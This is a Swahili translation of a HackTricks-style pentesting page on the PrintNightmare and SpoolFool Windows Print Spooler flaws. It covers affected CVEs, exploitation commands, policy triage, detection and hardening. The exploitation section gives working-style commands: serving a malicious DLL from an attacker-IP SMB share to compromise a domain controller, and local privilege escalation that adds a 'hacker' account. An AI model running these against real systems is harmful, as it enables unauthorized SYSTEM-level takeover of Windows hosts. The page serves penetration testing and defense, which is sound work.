# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE ya Windows Print Spooler)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare ni jina la jumla la kundi la udhaifu katika huduma ya Windows **Print Spooler** unaoruhusu **utekelezaji wa msimbo wowote kama SYSTEM** na, wakati spooler inapatikana kupitia RPC, **utekelezaji wa msimbo wa mbali (RCE) kwenye vidhibiti vya kikoa na seva za faili**. CVE zinazotumiwa zaidi ni **CVE-2021-1675** (hapo awali iliainishwa kama LPE) na **CVE-2021-34527** (RCE kamili). Matatizo yaliyofuata kama vile **CVE-2021-34481 (“Point & Print”)** na **CVE-2022-21999 (“SpoolFool”)** yanathibitisha kuwa eneo la mashambulizi bado halijafungwa kabisa.

Ikiwa unatafuta **kulazimisha uthibitishaji / relay** kupitia spooler badala ya **RCE/LPE inayotumia viendeshi**, angalia [ukurasa huu mwingine kuhusu matumizi mabaya ya kulazimisha kichapishi](printers-spooler-service-abuse.md). Ukurasa huu unalenga **kupakia viendeshi / DLL kama SYSTEM**.

Kwa mafuriko tofauti ya heap ya **uhesabuji wa fomu** na kikomo chake cha kufikiwa ndani ya mchakato kinachohitaji msimamizi pamoja na `SeDebugPrivilege`, tazama [urefu wa matokeo uliotangazwa na mpigaji na mifuatano iliyopakiwa kuelekea nyuma](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Vipengele vilivyo hatarini na CVE

| Mwaka | CVE | Jina fupi | Mbinu ya msingi | Vidokezo |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“Ndoto ya Kuchapisha #1”|LPE|Iliwekewa kiraka katika CU ya Juni 2021 lakini ikakwepwa na CVE-2021-34527|
|2021|CVE-2021-34527|“Ndoto ya Kuchapisha”|RCE/LPE|`AddPrinterDriverEx` huruhusu watumiaji walioidhinishwa kupakia DLL ya kiendeshi kutoka kwenye ushiriki wa mbali; baada ya Agosti 2021, kwa kawaida hili huhitaji sera za Point & Print zilizolegezwa|
|2021|CVE-2021-34481|“Elekeza na Uchapishe”|LPE|Usakinishaji wa viendeshi visivyotiwa saini na watumiaji wasio wasimamizi|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Uundaji wa saraka kiholela → upandikizaji wa DLL – hufanya kazi baada ya viraka vya 2021|

Zote hutumia vibaya mojawapo ya **mbinu za RPC za MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) au mahusiano ya uaminifu ndani ya **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Mbinu za unyonyaji

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Kuhatarisha Kidhibiti Kikoa kwa mbali (CVE-2021-34527)

Mtumiaji wa kikoa aliyethibitishwa lakini **asiye na upendeleo** anaweza kuendesha DLL kiholela kama **NT AUTHORITY\SYSTEM** kwenye seva ya uchapishaji ya mbali (mara nyingi DC) kwa:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

PoC maarufu zinajumuisha **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) na moduli za Benjamin Delpy za `misc::printnightmare / lsa::addsid` katika **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Kupandisha upendeleo kwenye mashine ya ndani (Windows yoyote inayotumika, 2021–2024)

API hiyo hiyo inaweza kuitwa **kwenye mashine ya ndani** ili kupakia kiendeshi kutoka `C:\Windows\System32\spool\drivers\x64\3\` na kupata upendeleo wa SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Uchunguzi wa kisasa kwenye mashine zilizowekewa viraka

Kwenye mashine iliyosasishwa kikamilifu, PoC za umma za PrintNightmare mara nyingi hushindwa kwa sababu Windows sasa kwa chaguomsingi huruhusu **wasimamizi pekee** kusakinisha viendeshi vya printa (`RestrictDriverInstallationToAdministrators=1` tangu Agosti 10, 2021). Kabla ya kujaribu unyonyaji kwenye lengwa, hakikisha kwanza kama mazingira yalirudisha nyuma mabadiliko hayo ya usalama kwa ajili ya mifumo ya zamani ya printa:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Thamani mbili dhaifu zinazovutia zaidi kwa kawaida ni hizi:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Kutoka Linux, hakikisha haraka kwamba lengwa linaonyesha violesura husika vya RPC vya uchapishaji kabla ya kuendesha PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Baadhi ya zana mpya zaidi za umma pia hutoa mtiririko salama zaidi wa **ukaguzi/orodha** kabla ya kutuma DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Ukipata `RPC_E_ACCESS_DENIED` (`0x8001011b`) ukiwa mtumiaji mwenye upendeleo mdogo, kwa kawaida unaona mpangilio chaguomsingi wa baada ya 2021, badala ya hitilafu ya usafirishaji.

> Kwenye Windows 11 22H2+ na miundo mipya zaidi ya kompyuta za mteja, uchapishaji wa mbali hutumia **RPC kupitia TCP** kwa chaguomsingi, na **RPC kupitia mabomba yenye majina** (`\PIPE\spoolss`) imezimwa isipokuwa iwashwe tena waziwazi. Baadhi ya PoC za zamani na maelezo ya maabara bado hudhani bomba lenye jina linafikika.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Matumizi mabaya ya Package Point & Print kwenye mitandao “iliyowekewa viraka”

Mazingira mengi ya biashara yaliendelea **kuwa hatarini kutokana na sera** baada ya viraka vya awali vya mwaka 2021, kwa sababu taratibu za dawati la usaidizi au seva za uchapishaji bado zilihitaji watumiaji wasio wasimamizi kusakinisha/kusasisha viendeshi. Kwa vitendo, mbinu za mashambulizi huwa:

- Ikiwa vidokezo vya usalama vimezimwa kabisa, **PrintNightmare ya kawaida ya kuweka DLL kiholela** bado ndiyo njia fupi zaidi.
- Ikiwa `Only use Package Point and Print` imewashwa, kwa kawaida unahitaji kubadili na kutumia njia ya **kiendeshi kilichosainiwa kinachotambua vifurushi** badala ya kuweka DLL ghafi.<sup>[[3]](#references)</sup>
- Utafiti wa 2024 ulionyesha kwamba **`Package Point and Print - Approved servers` peke yake si mpaka thabiti wa uaminifu**: ikiwa mshambuliaji anaweza kughushi au kuteka nyara utatuzi wa majina kwa seva moja ya uchapishaji iliyoidhinishwa, waathiriwa bado wanaweza kuelekezwa kwenye seva hasidi inayotimiza ukaguzi wa sera.<sup>[[4]](#references)</sup>
- Hata kuchanganya uimarishaji wa UNC na kulazimisha RPC kupitia SMB kunaweza kuwa dhaifu, kwa sababu kompyuta za kisasa za wateja zinaweza **kurudi kutumia RPC kupitia TCP**.<sup>[[4]](#references)</sup>

Ndiyo maana unyonyaji wa kisasa wa aina ya PrintNightmare mara nyingi huhusu zaidi **kutumia vibaya sera ya usambazaji wa printa za kampuni** kuliko kurudia PoC ya awali ya 2021 bila mabadiliko.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – kukwepa marekebisho ya 2021

Viraka vya Microsoft vya 2021 vilizuia upakiaji wa viendeshi ukiwa mbali lakini **havikuimarisha ruhusa za saraka**. SpoolFool hutumia vibaya kigezo cha `SpoolDirectory` kuunda saraka yoyote chini ya `C:\Windows\System32\spool\drivers\`, huweka DLL yenye programu hasidi, kisha hulazimisha spooler kuipakia:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Unyonyaji huu hufanya kazi kwenye Windows 7 hadi Windows 11 na Server 2012R2 hadi 2022 zilizosakinishiwa viraka vyote, kabla ya masasisho ya Februari 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Ugunduzi na utafutaji wa vitisho

* **Kumbukumbu za PrintService** – washa chaneli ya *Microsoft-Windows-PrintService/Operational* na ufuatilie **Kitambulisho cha Tukio 316** (kiendeshi kimeongezwa/kusasishwa; kwa kawaida hujumuisha majina ya DLL) katika majaribio yaliyofaulu na yaliyoshindwa. Linganisha na **Kitambulisho cha Tukio 808/811** ili kugundua hitilafu zinazotiliwa shaka za kupakia moduli/kiendeshi cha spooler.
* **Sysmon** – `Event ID 7` (picha imepakiwa) au `11/23` (faili limeandikwa/kufutwa) ndani ya `C:\Windows\System32\spool\drivers\*` wakati mchakato mzazi ni **spoolsv.exe**.
* **Mfuatano wa michakato** – toa arifa kila **spoolsv.exe** inapozindua `cmd.exe`, `rundll32.exe`, PowerShell, au mchakato wowote tegemezi usiotarajiwa ambao haujasainiwa.
* **Taarifa za mtandao** – upakuaji usiotarajiwa wa SMB kutoka `spoolsv.exe` kwenda kwenye ushiriki unaodhibitiwa na mshambuliaji, au trafiki isiyo ya kawaida ya RPC ya printa kutoka kwa seva ambazo hazipaswi kufanya kazi kama seva za uchapishaji, ni viashiria muhimu vya uchunguzi.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Kupunguza hatari na kuimarisha usalama

1. **Weka kiraka!** – Sakinisha sasisho limbikizi la hivi karibuni kwenye kila kompyuta mwenyeji ya Windows iliyosakinishiwa huduma ya Print Spooler.
2. **Zima spooler pale ambapo haihitajiki**, hasa kwenye Vidhibiti vya Kikoa:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Zuia miunganisho ya mbali** huku uchapishaji wa ndani ukiendelea kuruhusiwa – Sera ya Kikundi: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Weka Point & Print itumiwe na wasimamizi pekee** kwa kuweka:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Mwongozo wa kina unapatikana katika Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Ikiwa mahitaji ya biashara yatalazimisha kuweka `RestrictDriverInstallationToAdministrators=0`, chukulia sera nyingine zote za printa kuwa **hatua za kupunguza hatari kwa sehemu tu**. Kwa kiwango cha chini, pendelea **viendeshi vinavyotambua vifurushi**, washa **Tumia Point and Print ya Vifurushi pekee**, na zuia **Seva zilizoidhinishwa za Point and Print ya Vifurushi** kwa seva mahususi za uchapishaji ndani ya msitu wa Active Directory.<sup>[[3]](#references)</sup>
6. **Usirudishe nyuma faragha ya RPC ya printa** kwa sababu tu ya kurekebisha ulinganishaji wa printa uliovunjika. Mazingira yaliyoweka `RpcAuthnLevelPrivacyEnabled=0` yanabatilisha uimarishaji wa usalama ulioongezwa kwa ajili ya **CVE-2021-1678** , na kwa kawaida yanahitaji kuchunguzwa kwa makini zaidi wakati wa ukaguzi.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Utafiti / zana zinazohusiana

* Moduli za [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – utekelezaji wa kawaida wa Impacket wenye hali za `-check`, `-list`, na `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – kifuniko chenye usambazaji wa SMB uliojengewa ndani, uwezo wa kulenga mifumo mingi, na hali za `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – matumizi mabaya ya kiendeshi cha printa chenye udhaifu unachokileta mwenyewe kupitia Point & Print ya vifurushi
* Udhaifu wa SpoolFool na uchambuzi wake
* Viraka vidogo vya 0patch vya SpoolFool na hitilafu nyingine za spooler

Ikiwa ungependa **kulazimisha uthibitishaji** kupitia spooler badala ya kupakia kiendeshi, nenda kwenye [matumizi mabaya ya huduma ya spooler ya printa](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Microsoft – KB5005652: Dhibiti tabia mpya chaguomsingi ya usakinishaji wa viendeshi kupitia Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – Mpumbavu wa Spool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Mwongozo wa vitendo wa PrintNightmare mwaka wa 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare bado haijaisha](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Kutumia Uhandisi wa Kubadilisha ER 11 (PDF kamili ya utafiti)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
